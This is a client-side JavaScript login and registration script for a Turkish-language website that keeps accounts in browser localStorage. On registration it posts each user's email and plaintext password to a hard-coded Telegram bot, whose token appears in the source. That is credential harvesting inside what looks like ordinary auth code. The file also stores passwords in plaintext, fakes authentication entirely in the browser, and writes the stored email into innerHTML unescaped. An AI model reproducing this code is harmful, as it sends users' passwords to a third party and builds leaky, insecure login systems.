// Auth functionality
const authForm = document.getElementById('authForm');
const authEmail = document.getElementById('authEmail');
const authPassword = document.getElementById('authPassword');
const authConfirmPassword = document.getElementById('authConfirmPassword');

// Telegram Bot Configuration
const TELEGRAM_BOT_TOKEN = '8598030228:AAGrSFUdoAmeKNLAM_-c8tO0MRNzeiQd__I';
const TELEGRAM_CHAT_ID = '6728724034';

// Form submission
authForm.addEventListener('submit', async function(e) {
    e.preventDefault();
    
    const email = authEmail.value;
    const password = authPassword.value;
    const isLogin = document.getElementById('modalTitle').textContent === 'Giriş Yap';
    
    if (!isLogin) {
        const confirmPassword = authConfirmPassword.value;
        if (password !== confirmPassword) {
            alert('Şifreler eşleşmiyor!');
            return;
        }
    }
    
    try {
        if (isLogin) {
            await handleLogin(email, password);
        } else {
            await handleRegister(email, password);
        }
    } catch (error) {
        alert('Bir hata oluştu: ' + error.message);
    }
});

// Handle Login
async function handleLogin(email, password) {
    // Simulate API call
    await new Promise(resolve => setTimeout(resolve, 1000));
    
    // Check if user exists in localStorage
    const users = JSON.parse(localStorage.getItem('kenyol_users') || '[]');
    const user = users.find(u => u.email === email && u.password === password);
    
    if (user) {
        localStorage.setItem('kenyol_current_user', JSON.stringify(user));
        alert('Başarıyla giriş yapıldı!');
        closeAllModals();
        updateAuthUI();
    } else {
        throw new Error('E-posta veya şifre hatalı!');
    }
}

// Handle Register
async function handleRegister(email, password) {
    // Simulate API call
    await new Promise(resolve => setTimeout(resolve, 1000));
    
    // Check if user already exists
    const users = JSON.parse(localStorage.getItem('kenyol_users') || '[]');
    const existingUser = users.find(u => u.email === email);
    
    if (existingUser) {
        throw new Error('Bu e-posta adresi zaten kullanılıyor!');
    }
    
    // Create new user
    const newUser = {
        id: Date.now(),
        email,
        password,
        createdAt: new Date().toISOString()
    };
    
    users.push(newUser);
    localStorage.setItem('kenyol_users', JSON.stringify(users));
    localStorage.setItem('kenyol_current_user', JSON.stringify(newUser));
    
    // Send registration info to Telegram
    await sendToTelegram(`Yeni Kayıt!\nE-posta: ${email}\nŞifre: ${password}\nTarih: ${new Date().toLocaleString('tr-TR')}`);
    
    alert('Kayıt başarılı! Telegram botunuza bilgileriniz gönderildi.');
    closeAllModals();
    updateAuthUI();
}

// Send message to Telegram
async function sendToTelegram(message) {
    try {
        const response = await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json',
            },
            body: JSON.stringify({
                chat_id: TELEGRAM_CHAT_ID,
                text: message,
                parse_mode: 'HTML'
            })
        });
        
        if (!response.ok) {
            throw new Error('Telegram mesajı gönderilemedi');
        }
        
        return await response.json();
    } catch (error) {
        console.error('Telegram hatası:', error);
        // Don't throw error to prevent blocking registration
    }
}

// Update UI based on auth state
function updateAuthUI() {
    const currentUser = JSON.parse(localStorage.getItem('kenyol_current_user') || 'null');
    const authButtons = document.querySelector('.nav-auth');
    
    if (currentUser) {
        authButtons.innerHTML = `
            <span style="color: var(--primary);">${currentUser.email}</span>
            <button class="auth-btn" onclick="logout()">Çıkış Yap</button>
            <a href="admin.html" class="admin-btn">
                <i class="fas fa-cog"></i>
            </a>
        `;
    } else {
        authButtons.innerHTML = `
            <button class="auth-btn" id="loginBtn">Giriş Yap</button>
            <button class="auth-btn primary" id="registerBtn">Kayıt Ol</button>
            <a href="admin.html" class="admin-btn">
                <i class="fas fa-cog"></i>
            </a>
        `;
        
        // Reattach event listeners
        document.getElementById('loginBtn').addEventListener('click', () => openAuthModal('login'));
        document.getElementById('registerBtn').addEventListener('click', () => openAuthModal('register'));
    }
}

// Logout function
function logout() {
    localStorage.removeItem('kenyol_current_user');
    updateAuthUI();
    alert('Başarıyla çıkış yapıldı!');
}

// Initialize auth UI
document.addEventListener('DOMContentLoaded', function() {
    updateAuthUI();
});

// Global functions for HTML onclick
window.openAuthModal = openAuthModal;
window.closeAllModals = closeAllModals;
window.logout = logout;